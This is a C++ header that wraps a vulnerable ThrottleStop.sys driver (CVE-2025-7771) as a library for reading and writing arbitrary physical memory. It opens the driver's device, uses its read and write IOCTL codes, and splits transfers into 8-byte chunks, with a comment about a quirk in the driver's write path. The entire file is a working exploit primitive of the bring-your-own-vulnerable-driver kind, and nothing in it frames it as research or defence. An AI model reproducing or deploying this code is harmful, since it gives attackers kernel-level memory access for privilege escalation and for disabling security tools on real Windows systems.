#pragma once
// ThrottleStop.sys phys mem rw (CVE-2025-7771), ioctls only take 8 bytes at a time

#include <windows.h>
#include <winioctl.h>
#include <stdint.h>

namespace pm {

constexpr uint32_t IOCTL_READ_PHYS  = 0x80006498;
constexpr uint32_t IOCTL_WRITE_PHYS = 0x8000649C;

class physmem {
    HANDLE h_ = INVALID_HANDLE_VALUE;
    uint64_t ram_max_ = 0;

    bool in_ram(uint64_t pa, uint32_t sz) const {
        if (!ram_max_ || sz == 0) return false;
        if (pa >= ram_max_) return false;
        return (uint64_t)sz <= ram_max_ - pa;
    }

    bool read8(uint64_t pa, void* out, uint32_t sz) {
        if (!in_ram(pa, sz)) { memset(out, 0, sz); return false; }
        DWORD ret = 0;
        return DeviceIoControl(h_, IOCTL_READ_PHYS, &pa, 8, out, sz, &ret, nullptr) && ret == sz;
    }
    bool write8(uint64_t pa, const void* in, uint32_t sz) {
        if (!in_ram(pa, sz) || sz == 0 || sz > 8) return false;
        uint8_t buf[16] = {};
        *reinterpret_cast<uint64_t*>(buf) = pa;
        memcpy(buf + 8, in, sz);
        DWORD ret = 0;
        // must pass the real size here, sending 16 makes the driver always write 8 bytes
        return DeviceIoControl(h_, IOCTL_WRITE_PHYS, buf, 8 + sz, nullptr, 0, &ret, nullptr);
    }

public:
    bool open() {
        close();
        h_ = CreateFileW(L"\\\\.\\ThrottleStop", GENERIC_READ | GENERIC_WRITE,
                         0, nullptr, OPEN_EXISTING, FILE_ATTRIBUTE_NORMAL, nullptr);
        if (h_ == INVALID_HANDLE_VALUE) return false;
        unsigned long long kb = 0;
        if (!GetPhysicallyInstalledSystemMemory(&kb) || !kb) {
            MEMORYSTATUSEX ms{};
            ms.dwLength = sizeof(ms);
            if (GlobalMemoryStatusEx(&ms)) kb = ms.ullTotalPhys / 1024ULL;
        }
        ram_max_ = kb * 1024ULL;
        if (!ram_max_) { close(); return false; }
        return true;
    }
    void close() {
        if (h_ != INVALID_HANDLE_VALUE) CloseHandle(h_);
        h_ = INVALID_HANDLE_VALUE;
    }
    ~physmem() { close(); }

    bool ok() const { return h_ != INVALID_HANDLE_VALUE; }
    uint64_t ram_max() const { return ram_max_; }

    bool read(uint64_t pa, void* out, size_t size) {
        uint8_t* p = static_cast<uint8_t*>(out);
        for (size_t off = 0; off < size; off += 8) {
            uint32_t chunk = (uint32_t)((size - off) < 8 ? (size - off) : 8);
            if (!read8(pa + off, p + off, chunk)) return false;
        }
        return true;
    }
    bool write(uint64_t pa, const void* in, size_t size) {
        const uint8_t* p = static_cast<const uint8_t*>(in);
        for (size_t off = 0; off < size; off += 8) {
            uint32_t chunk = (uint32_t)((size - off) < 8 ? (size - off) : 8);
            if (!write8(pa + off, p + off, chunk)) return false;
        }
        return true;
    }
    template <typename T> T read(uint64_t pa) { T v{}; read(pa, &v, sizeof(T)); return v; }
    template <typename T> bool write(uint64_t pa, const T& v) { return write(pa, &v, sizeof(T)); }
};

} // namespace pm
